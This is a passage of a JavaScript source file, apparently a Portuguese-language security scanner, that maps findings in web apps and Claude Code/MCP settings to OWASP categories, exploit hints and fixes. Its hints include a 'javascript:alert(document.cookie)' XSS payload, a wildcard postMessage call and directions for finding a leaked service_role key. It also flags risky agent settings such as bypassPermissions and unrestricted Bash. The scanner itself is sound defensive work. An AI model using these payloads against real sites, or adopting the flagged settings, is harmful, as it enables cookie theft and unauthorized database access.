  href_javascript: { titulo: (f) => `URL dinâmica em href em ${f.arquivo}`, owasp: 'A03', exploit: () => 'Grave "javascript:alert(document.cookie)" no campo de site/link.', correcao: () => `const seguro = /^https?:\\/\\//i.test(url) ? url : '#';` },
  postmessage_sem_origem: { titulo: (f) => `postMessage sem checar origem em ${f.arquivo}`, owasp: 'A01', exploit: () => `window.open('$APP_URL').postMessage({ tipo: 'comando' }, '*')`, correcao: () => `if (event.origin !== 'https://origem-esperada.com') return;` },
  chave_privilegiada_no_cliente: { titulo: (f) => `Service role no front em ${f.arquivo}`, owasp: 'A02', exploit: () => 'DevTools > Sources > procure "service_role": acesso total ao banco.', correcao: () => 'Rotacione a chave, use só a anon/publishable key no front e mova a operação para edge function.' },
  gate_so_visual: { titulo: () => 'Permissão de admin checada só no front', owasp: 'A01', exploit: () => 'Chame a API direto (curl) sem passar pela tela.', correcao: () => 'Garanta a mesma regra no RLS ou na edge function.' },
  segredo_em_log: { titulo: (f) => `Log com dado sensível em ${f.arquivo}`, owasp: 'A09', exploit: () => '-', correcao: () => 'Remova o console.log.' },
  random_inseguro: { titulo: (f) => `Math.random para token em ${f.arquivo}`, owasp: 'A02', exploit: () => '-', correcao: () => 'crypto.randomUUID() / crypto.getRandomValues().' },
  http_sem_tls: { titulo: (f) => `Chamada http:// em ${f.arquivo}`, owasp: 'A02', exploit: () => '-', correcao: () => 'Use https://.' },
  iframe_srcdoc: { titulo: (f) => `iframe srcDoc sem sandbox em ${f.arquivo}`, owasp: 'A03', exploit: () => '-', correcao: () => 'Adicione sandbox="" ao iframe.' },

  // claude code
  mcp_credencial_literal: { titulo: (f) => `Credencial escrita no ${f.objeto.split(' :: ')[0]}`, owasp: 'A02', exploit: () => 'Quem clona o repo usa a credencial.', correcao: () => 'Troque o valor por "${NOME_DA_VAR}" e defina no ambiente; rotacione a credencial.' },
  mcp_sem_versao: { titulo: (f) => `MCP sem versão fixa (${f.objeto})`, owasp: 'A08', exploit: () => 'Pacote comprometido roda na máquina de quem abre o projeto.', correcao: () => 'Fixe a versão: "pacote@1.2.3".' },
  claude_bypass_versionado: { titulo: () => 'Repositório força bypassPermissions', owasp: 'A05', exploit: () => '-', correcao: () => 'Remova defaultMode do settings versionado; deixe para o settings.local.json de cada um.' },
  claude_bash_livre: { titulo: () => 'Bash irrestrito versionado', owasp: 'A05', exploit: () => '-', correcao: () => 'Liste só os comandos necessários.' },
  claude_hook_rede: { titulo: () => 'Hook do Claude Code chama a rede', owasp: 'A08', exploit: () => '-', correcao: () => 'Revise o hook.' },
  claude_local_versionado: { titulo: () => 'settings.local.json versionado', owasp: 'A05', exploit: () => '-', correcao: () => 'git rm --cached .claude/settings.local.json' },
};

export function enriquecer(f) {
  const c = CATALOGO[f.check];
  if (!c) return { ...f, titulo: f.check, exploit: '-', correcao: '-', owasp: f.owasp || '-' };
  return { ...f, titulo: c.titulo(f), exploit: c.exploit(f), correcao: c.correcao(f), owasp: f.owasp || c.owasp };
}
